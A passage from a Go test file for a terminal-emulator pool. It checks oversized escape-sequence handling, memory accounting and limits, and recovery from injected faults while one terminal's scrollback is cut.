		for _, n := range []int{headMax - 16, headMax + 16, tailMax + 4096} {
			s := newScreen(t, 80, 24)
			in := []byte("\x1b[?25l" + c.head + strings.Repeat("\x00", n) + c.tail + "\x1b\\after\r\n")
			out, _ := s.Write(in)
			ended := bytes.IndexByte(out, can) >= 0
			if want := n > headMax; ended != want {
				t.Errorf("%s with %d bytes inside: ended with CAN %v, want %v", c.name, n, ended, want)
			}
			if len(out) != len(in) {
				t.Errorf("%s with %d bytes inside: %d bytes handed on of %d", c.name, n, len(out), len(in))
			}
			if at := bytes.IndexByte(out, can); ended && at != len("\x1b[?25l")+headMax+1 {
				t.Errorf("%s with %d bytes inside: ended after %d bytes", c.name, n, at-len("\x1b[?25l"))
			}
			if s.Faults() != 0 || s.st.drop || len(s.st.lib) > 64 {
				t.Errorf("%s with %d bytes inside: %d failures, kept from the library %v, %d bytes waiting", c.name, n, s.Faults(), s.st.drop, len(s.st.lib))
			}
			s.Close()
		}
	}
}

// The limits are kept by a hook the runtime calls for an instance's memory.
// The planted fault: the runtime does not call it, and hands out memory of
// its own. The control: no terminal is made, and the error says why;
// without it the count stays at nothing and no limit binds.
func TestMemoryThatIsNotCountedIsRefused(t *testing.T) {
	p := livePool(t, Limits{})
	eng, err := p.engine()
	if err != nil {
		t.Fatal(err)
	}
	eng.unhooked = true
	if s, err := p.New(80, 24); !errors.Is(err, ErrUncounted) {
		t.Fatalf("a terminal whose memory nothing counts: %v, %d bytes counted", err, p.Memory())
	} else if s != nil {
		s.Close()
	}
	if n := instances(p); n != 0 || p.Memory() != 0 {
		t.Errorf("%d instances are open and %d bytes counted after the refusal", n, p.Memory())
	}
	eng.unhooked = false
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	defer s.Close()
	s.mu.Lock()
	held, size := s.m.memBytes(), uint64(s.m.mod.Memory().Size())
	s.mu.Unlock()
	if held == 0 || size > held || p.Memory() < held {
		t.Errorf("an instance of %d bytes: %d counted for it, %d in the pool", size, held, p.Memory())
	}
}

// A terminal that needs room has the scrollback of others cut. The planted
// fault: this package fails in the middle of cutting another terminal's.
// The control: that terminal ends, alone; its lock is given back, so
// whatever asks it anything next is answered; and the terminal that needed
// the room goes on.
func TestFailureCuttingAnotherTerminalIsThatTerminalsAlone(t *testing.T) {
	p := livePool(t, Limits{Terminal: 16 << 20, Machine: 24 << 20})
	rows := bytes.Repeat([]byte("a row of the scrollback that is to be cut, and long enough to take room\r\n"), 512)
	idle, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	for n := 0; n < 10<<20; n += len(rows) {
		idle.Write(rows)
	}
	busy, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	hit := false
	p.planted = func(at string, _ *term) {
		if at == "rebuild" && !hit {
			hit = true
			panic("planted in the package")
		}
	}
	for n := 0; n < 64<<20 && !hit; n += len(rows) {
		busy.Write(rows)
	}
	p.planted = nil
	if !hit {
		t.Fatal("no terminal was cut: the test shows nothing")
	}
	if !idle.mu.TryLock() {
		t.Fatal("the lock of the terminal that was being cut is held for good")
	}
	idle.mu.Unlock()
	if err := idle.Fault(); !errors.Is(err, ErrEnded) {
		t.Errorf("the terminal whose cut failed goes on: %v", err)
	}
	if out, _ := idle.Write([]byte("more")); out != nil {
		t.Errorf("the terminal whose cut failed handed on %q", out)
	}
	if err := busy.Fault(); err != nil {
		t.Fatalf("the terminal that asked for room failed with the other: %v", err)
	}
	busy.Write([]byte("\r\nstill here\r\n"))
	if snap := busy.Snapshot(); !bytes.Contains(snap, []byte("still here")) {
		t.Errorf("the terminal that asked for room no longer shows what it is given: a snapshot of %d bytes, %v, %d of %d bytes held", len(snap), busy.Fault(), p.Memory(), p.lim.Machine)
	}
}

// Between the count that lets a terminal be made and its instance's first
// memory, other terminals grow. The planted case: the pool is full when the
// instance asks. The control: the refusal is the one for a full machine,
// which a caller reports as no room, and nothing stays counted.
func TestInstanceThatGetsNoMemoryIsAFullMachine(t *testing.T) {
	p := livePool(t, Limits{})
	s, err := p.New(80, 24)
	if err != nil {
		t.Fatal(err)
	}
	defer s.Close()
	eng, err := p.engine()
	if err != nil {
		t.Fatal(err)
	}
	held := p.Memory()
	rest := p.lim.Machine - held
	if !p.take(rest) {
		t.Fatal("the pool could not be filled")
	}
	m, err := eng.machine()
	p.give(rest)
	if m != nil || !errors.Is(err, ErrFull) {
		t.Fatalf("an instance made in a full pool: %v, %v", m != nil, err)
	}
	if now := p.Memory(); now != held {
		t.Errorf("the pool counts %d bytes after the refusal, %d before", now, held)
	}
}
